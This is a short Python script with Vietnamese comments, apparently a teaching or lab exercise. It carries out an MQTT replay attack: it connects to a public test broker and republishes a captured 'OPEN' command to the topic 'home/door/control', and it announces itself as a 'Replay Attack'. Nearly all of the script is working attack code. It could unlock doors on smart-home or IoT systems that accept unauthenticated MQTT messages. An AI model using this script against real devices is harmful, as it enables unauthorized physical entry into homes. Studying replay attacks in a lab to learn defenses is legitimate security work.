import paho.mqtt.client as mqtt
import time

# Khởi tạo (Sửa lỗi API version nếu cần)
client = mqtt.Client() 
client.connect("test.mosquitto.org", 1883)
client.loop_start() # Bắt đầu luồng gửi nhận
print("Đang thực hiện Replay Attack...")
# Gửi lại gói tin y hệt nội dung đã bắt được trên Wireshark
client.publish("home/door/control", "OPEN")

time.sleep(2) # Đợi 2 giây để chắc chắn tin nhắn đã đi
client.loop_stop()
client.disconnect()